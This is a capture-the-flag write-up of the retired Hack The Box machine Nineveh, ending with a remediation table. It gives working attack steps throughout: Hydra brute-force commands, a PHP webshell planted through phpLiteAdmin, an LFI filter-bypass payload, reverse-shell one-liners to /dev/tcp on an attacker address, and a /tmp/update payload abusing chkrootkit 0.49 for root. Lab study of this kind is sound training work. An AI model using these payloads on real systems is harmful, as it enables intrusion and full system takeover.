# Hack The Box — Nineveh

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux
**Target IP:** 10.10.10.43
**Skills:** Credential brute-forcing (Hydra) and PHP type-juggling login bypass, phpLiteAdmin ≤1.9.3 authenticated remote PHP code injection, Local File Inclusion (LFI) parameter-filter bypass, LFI-to-RCE via a `phpinfo()` file-upload race condition, steganography (binwalk) SSH key extraction, port knocking, chkrootkit 0.49 local privilege escalation (`/tmp/update` typo bug)
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Nineveh is a chain of several individually well-documented but distinct vulnerabilities across two web services. Weak passwords on both an HTTP login form and an HTTPS phpLiteAdmin panel are brute-forced, and a known phpLiteAdmin code-injection technique is combined with a filtered LFI bug on the HTTP side to get a web shell as `www-data`. A hidden SSH key is extracted from an image via steganography, but SSH itself is closed until a specific port-knock sequence is replayed to open it. Root comes from a well-known local privilege-escalation bug in an outdated version of `chkrootkit`, which the box runs on a schedule as root.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 80 | HTTP |
| 443 | HTTPS |

The hostname `nineveh.htb` is disclosed in the HTTPS certificate and added to `/etc/hosts`. A virtual-host brute force against the hostname returns nothing additional.

### Web enumeration (port 80)
The root page is a default Apache success page. Directory brute-forcing finds:
- `/info.php` — a `phpinfo()` page (noted for later)
- `/department` — a login form later found vulnerable to username enumeration
- `/server-status`

### Web enumeration (port 443)
The root page shows only an image. Directory brute-forcing finds:
- `/db` — a **phpLiteAdmin 1.9** login page
- `/server-status`
- `/secure_notes` — displays another image, later revisited

## Initial Access

**Technique 1: Credential brute-forcing both login panels**

Both discovered login forms are attacked with Hydra:
```bash
hydra -l admin -p /usr/share/wordlists/rockyou.txt 10.10.10.43 http-post-form "/department/login.php:username=^USER^&password=^PASS^:invalid" -t 64
```
recovers `admin : [REDACTED]` for the HTTP `/department` login. A **PHP type-juggling** bypass also works against this same form independently (submitting `password[]=` as an array instead of a string can make certain loose PHP comparisons — e.g. in code using `==` rather than `===` against a hash — evaluate as true regardless of the real password, depending on exactly how the backend compares credentials).

```bash
hydra 10.10.10.43 -l admin -P /usr/share/seclists/Passwords/twitter-banned.txt https-post-form "/db/index.php:password=^PASS^&remember=yes&login=Log+In&proc_login=true:Incorrect password"
```
recovers the phpLiteAdmin password (`[REDACTED]`) separately.

**Technique 2: phpLiteAdmin ≤1.9.3 authenticated remote PHP code injection**

Logging into phpLiteAdmin shows a single, empty database. phpLiteAdmin manages **SQLite** databases, which are just single files on disk — and critically, this version lets an authenticated user **name a new database with an arbitrary extension**, including `.php`. Combined with the ability to set a column's **default value** when creating a table, a malicious database file can be constructed where the stored "default value" is actually PHP code — and because SQLite files are structured in a way that leaves string data like this readable as plain text within the file, placing `<?php system($_REQUEST['cmd']); ?>` in a default-value field means that exact string ends up verbatim inside the `.php`-named database file, which PHP will then interpret as a script if the file is ever requested over HTTP:
```
Database name: lord.php
Table: sploit
Column default value: <?php system($_REQUEST['cmd']); ?>
```
phpLiteAdmin stores newly created databases in a predictable location (`/var/tmp/` on this box), but that path isn't directly web-reachable — this is where the second vulnerability comes in.

**Technique 3: Local File Inclusion in `manage.php`, chained to execute the planted phpLiteAdmin webshell**

Logging into the `/department` panel with the recovered HTTP credentials redirects to `manage.php`, which includes a "notes" feature that loads `?notes=files/ninevehNotes.txt`. Testing this parameter for path traversal is initially blocked by a backend check requiring the literal substring `ninevehNotes` to appear somewhere in the value — but since the check only requires that *substring* to be **present**, not that it describe the actual path being loaded, a payload can satisfy the filter while still traversing elsewhere:
```
/ninevehNotes/../etc/passwd
```
This confirms LFI. Pointing the same technique at the phpLiteAdmin-planted webshell file and passing a `cmd` parameter through it executes arbitrary commands:
```
http://10.10.10.43/department/manage.php?notes=/ninevehNotes/../var/tmp/lord.php&cmd=bash -c 'bash -i >%26 /dev/tcp/10.10.14.54/9001 0>%261'
```
```bash
nc -nlvp 9001
```
This returns a shell as `www-data`.

*(An alternative route to the same outcome, documented for completeness: since `/info.php`'s `phpinfo()` output discloses `file_uploads = On`, the same LFI can instead be chained with a PHP **session-file race condition** — uploading a file causes PHP to briefly write attacker-controlled content into a temporary session file under `/tmp`, which the LFI then includes during the narrow window before PHP deletes it, achieving Local-File-Inclusion-to-Remote-Code-Execution without needing phpLiteAdmin at all. A published Python script automating this race was used as an alternate path to the same `www-data` shell.)*

User flag: `[REDACTED]`

**Technique 4: Steganography-based SSH key extraction, then port knocking to reach SSH**

With a shell as `www-data`, attention returns to the image found earlier at `/secure_notes`. Running `binwalk` against it:
```bash
binwalk nineveh.png
```
identifies embedded **Zlib-compressed data** hidden inside the file beyond its normal image content — confirming steganographic concealment rather than a plain image. Extracting it:
```bash
binwalk -e nineveh.png
```
recovers an SSH keypair, with the public key identifying the username **`amrois`**. However, SSH (port 22) doesn't appear open in any scan. Enumerating running processes as `www-data`:
```bash
ps auxww
```
shows **`knockd`** running — a port-knocking daemon that dynamically rewrites firewall rules once a specific sequence of connection attempts to otherwise-closed ports is observed, intended as an extra layer of obscurity/access control before SSH is even reachable. Reading its configuration:
```
[openSSH]
sequence = 571, 290, 911
seq_timeout = 5
```
Replaying the exact sequence within the 5-second window opens port 22 specifically for the knocking client's IP:
```bash
for i in 571 290 911; do nmap -Pn -p $i --host_timeout 201 --max-retries 0 10.10.10.43; done
```
```bash
nmap -p 22 10.10.10.43
```
confirms SSH is now open, and the extracted key authenticates directly:
```bash
ssh -i id_rsa_nineveh_amrois amrois@10.10.10.43
```

## Privilege Escalation

**Technique: chkrootkit 0.49 local privilege escalation via a shell-quoting typo (`/tmp/update`)**

An unusual directory, `/report`, sits at the filesystem root with recently-modified files — a strong signal something is writing to it on a schedule. Running `pspy` confirms **`/usr/bin/chkrootkit`** executes repeatedly (via a root-owned cron job), consistent with the `/report` contents being its periodic output. `chkrootkit` is a legitimate tool meant to scan a system for signs of known rootkits — but version **0.49** contains a well-documented local privilege-escalation bug stemming from a **missing quote** around a shell variable assignment in its own source:
```bash
SLAPPER_FILES="${ROOTDIR}tmp/.bugtraq ${ROOTDIR}tmp/.bugtraq.c"
SLAPPER_FILES="$SLAPPER_FILES ${ROOTDIR}tmp/.unlock ${ROOTDIR}tmp/httpd \
${ROOTDIR}tmp/update ${ROOTDIR}tmp/.cinik ${ROOTDIR}tmp/.b"
```
Because of this quoting error, the script ends up checking for (and, under the right conditions, **executing**) a file at `/tmp/update` as part of its "Slapper worm" detection routine — a check that was never meant to run arbitrary attacker-controlled content, but does so here due to the bug. Since `/tmp` is world-writable and `chkrootkit` runs as root via cron, any executable file placed at that exact path runs with root's privileges the next time the scheduled scan fires:
```bash
echo -e '#!/bin/bash\n\nbash -i >& /dev/tcp/10.10.14.54/9003 0>&1' > /tmp/update
chmod +x /tmp/update
```
```bash
nc -nlvp 9003
```
Within a few minutes, the scheduled `chkrootkit` run executes `/tmp/update` as root, returning a root shell.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Weak passwords on both login panels | No rate limiting or account lockout, allowing straightforward offline-speed brute-forcing | Enforce strong, non-dictionary passwords; add rate limiting/lockout and MFA for administrative interfaces |
| phpLiteAdmin arbitrary database naming/content (code injection) | Authenticated users could create a database with a `.php` extension and attacker-controlled content, which the web server would then execute if reachable | Upgrade phpLiteAdmin past the affected version; never allow user-controlled file extensions for application-generated files stored anywhere near the webroot |
| LFI in `manage.php`'s notes parameter | Path validation only checked for a required substring rather than properly restricting the resolved path | Resolve and canonicalize included paths, then verify against an explicit allow-list rather than a substring check |
| Sensitive data (SSH private key) hidden via steganography in a publicly reachable image | Reliance on obscurity rather than actual access control to protect a credential | Never rely on steganography to protect secrets; store credentials in a proper secrets manager with real access control |
| chkrootkit 0.49 local privilege escalation | Shell-quoting bug in the tool's own source caused it to execute an attacker-writable file (`/tmp/update`) as root | Upgrade chkrootkit past the affected version; avoid running security-scanning tools with unnecessary elevated privileges against world-writable paths |

## Tools Used
- Nmap
- Gobuster/wfuzz (directory and vhost brute-forcing)
- Hydra
- Searchsploit (phpLiteAdmin RCE, chkrootkit LPE references)
- Burp Suite
- Netcat
- binwalk
- pspy
